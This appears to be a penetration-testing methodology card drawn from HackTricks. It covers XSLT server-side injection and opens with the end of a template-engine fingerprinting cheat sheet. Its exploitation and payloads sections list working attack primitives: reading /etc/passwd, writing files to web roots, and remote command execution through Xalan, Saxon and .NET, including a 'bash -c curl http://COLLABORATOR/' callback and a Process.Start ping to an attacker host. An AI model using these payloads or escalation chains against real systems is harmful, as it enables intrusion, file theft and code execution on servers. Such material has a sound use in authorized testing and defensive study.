- `#set($X="Velo")#set($Y="city")$X$Y` ⇒ **Velocity** (Java)
- `<%="j"_%>` → renders ⇒ **EJS**, else ⇒ **Underscore** (JS)
- `This{{printf "is "}}GO` then test whether `<` is HTML-encoded ⇒ Go **html/template** (encoded) vs **text/template** (raw)
- `Haml#{"OR"}Slim` ⇒ **Haml / Slim** (Ruby)
- `Erb<%="..."%>Erubis` ⇒ **ERB / Erubi / Erubis** (Ruby)
- `{{#if 0 includeZero=true}}Handlebars{{/if}}` ⇒ **Handlebars/Hogan/Pystache**, else ⇒ **Mustache**
- `Mako${" OR Chameleon OR "}Cheetah` → `<%doc</%doc>` ⇒ **Mako**, `<?python ?>` ⇒ **Chameleon**, else ⇒ **Cheetah**
- `Freemarker${" OR "}Groovy` → `${NUMBER?lower_abc}` ⇒ **Freemarker**, `${((char)NUMBER).toString()}` ⇒ **Groovy**
- `{{|reverse}}` ✓ → `{{|wordcount}}` ✓ ⇒ **Nunjucks** / ✗ ⇒ **Twig**;  `{{|reverse}}` ✗ ⇒ **Vue**
- `{{-Comment-}}` ⇒ **Blade** (Laravel)
- `{{ "<h1>Django OR Jinja2</h1>"|striptags }}` ✓ → `Djan{{ Jinja2.Django }}go` ✓ ⇒ **Django** / ✗ ⇒ **Jinja2**;  ✗ → `Torn{% comment %}ado` ✓ ⇒ **Tornado** / ✗ ⇒ **Bottle**

---

<!-- card:xslt-server-side-injection-extensible-stylesheet-language-transformations.md -->
### ▸ XSLT Server-Side Injection
*source: `methodology/cards/vuln/xslt-server-side-injection-extensible-stylesheet-language-transformations.md`*

# XSLT Server-Side Injection

`pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.md)

> Attacker-controlled XSLT stylesheets processed server-side enable processor fingerprinting, file read/write, SSRF, port scan, and RCE via PHP/Java/.NET extension functions.

## Fire when you see (fingerprints)
- Server-side XML->other-format transformation; stylesheet stored then accessed server-side
- Processor banners from system-property('xsl:vendor'): SAXON/Saxonica, libxslt/GNOME, Xalan/Apache, Microsoft/.NET
- PHP with php:function support (xmlns:php="http://php.net/xsl")
- lxml/Python XSLTAccessControl; XsltSettings.EnableScript / TrustedXslt (.NET)
- PDF generators, report/document converters accepting XML/XSL
- ESI/esi:include with stylesheet attribute


## Detection
- Upload fingerprint stylesheet reading system-property('xsl:version'/'xsl:vendor'/'xsl:vendor-url'/'xsl:product-*')
- Confirm SSRF with <xsl:include href="http://127.0.0.1:8000/xslt"/> or document('http://host:port') port scan
- JS injection test: <script>confirm("We're good");</script> in template
- Note document('/etc/passwd') on libxslt often fails (parsed as XML) - NOT proof of hardening; test unparsed-text() and processor-specific primitives instead


## Exploitation
- Read local file: unparsed-text('/etc/passwd','utf-8') (Saxon); document('/etc/passwd'); XXE ENTITY SYSTEM file:///etc/passwd; php:function('file_get_contents',...)
- Directory listing (PHP): php:function('opendir')+readdir; assert var_dump(scandir())
- SSRF / internal port scan via document() / xsl:include / esi:include
- Write file: XSLT2.0 xsl:result-document; Xalan redirect:write; libxslt EXSLT exsl:document to arbitrary writable path
- RCE PHP: php:function('shell_exec','...') / php:function('assert',...)
- RCE Java: Xalan rt:exec via java.lang.Runtime (blind); Saxon reflexive java:java.lang.Runtime (needs SaxonJ-PE/EE ALLOW_EXTERNAL_FUNCTIONS)
- RCE .NET: msxsl:script C# Process.Start (needs EnableScript; .NET Framework only, unsupported .NET Core/5+)
- Call PHP static class methods: php:function('XSL::stringToUrl',...)


## Escalation
- File write to web-served path (confirm) then to execution sink (cron-polled dir, parser auto-reload path, scheduled-task input) -> RCE
- Blind Java/command exec -> pivot to DNS/HTTP callback, file write, time delay (don't rely on stdout)
- exsl:document write into execution sink on libxslt
- GeoNetwork formatter upload chain


## Bypasses
- Parser asymmetry: XML parser hardened (resolve_entities=False/no_network=True) but stylesheet parser still default -> XXE fails but XSLT features reachable
- lxml XSLTAccessControl defaults allow file+network and only mediates transform-time I/O; xsl:import/xsl:include parsed BEFORE the hook so attacker stylesheet still fetched
- Failed document('/etc/passwd') (XML-parse error) does not mean sandboxed - fingerprint then use processor-specific payloads
- Failed Java/.NET exec doesn't rule out doc()/unparsed-text() primitives
- XML encoding not URL encoding when generating shell payloads: use & for literal &, %26 persists literally and breaks redirection


## Payloads
```
system-property('xsl:vendor') fingerprint stylesheet
<xsl:value-of select="unparsed-text('/etc/passwd','utf-8')"/>
<xsl:include href="http://127.0.0.1:8000/xslt"/>
php:function('file_get_contents','/path/to/file') ; php:function('shell_exec','sleep 10')
<exsl:document href="/var/www/html/test.txt" method="text">marker</exsl:document> (extension-element-prefixes="exsl")
Xalan: rt:exec($r,'bash -c curl http://COLLABORATOR/') with xmlns:rt=.../xalan/java/java.lang.Runtime
Saxon: xmlns:rt="java:java.lang.Runtime" rt:exec($r,'bash -c id > /tmp/saxon_pwned')
msxsl:script C# Process.Start("cmd.exe","/c ping attacker")
```


## Tools
- saxonb-xslt (libsaxonb-java)
- PayloadsAllTheThings XSLT Injection
- Fortify vulncat XSLT injection examples (C#/Java/PHP)
- Auto_Wordlists xslt.txt brute-force detection list


## Notes
- XSLT versions 1.0/2.0/3.0; v1 most common; libxslt=GNOME, Xalan=Apache, Saxon=Saxonica
- Post-fingerprint attack map: libxslt->document/exsl:document/php:function; Saxon->unparsed-text/result-document/Java ext; Xalan->Java namespaces blind; .NET->document+msxsl:script
- 0xdf HTB Conversor and IOActive Arnaboldi Blackhat 2015 are primary references


## Related
- network-services-pentesting/pentesting-web/geonetwork.md
- ESI injection (gosecure)

---

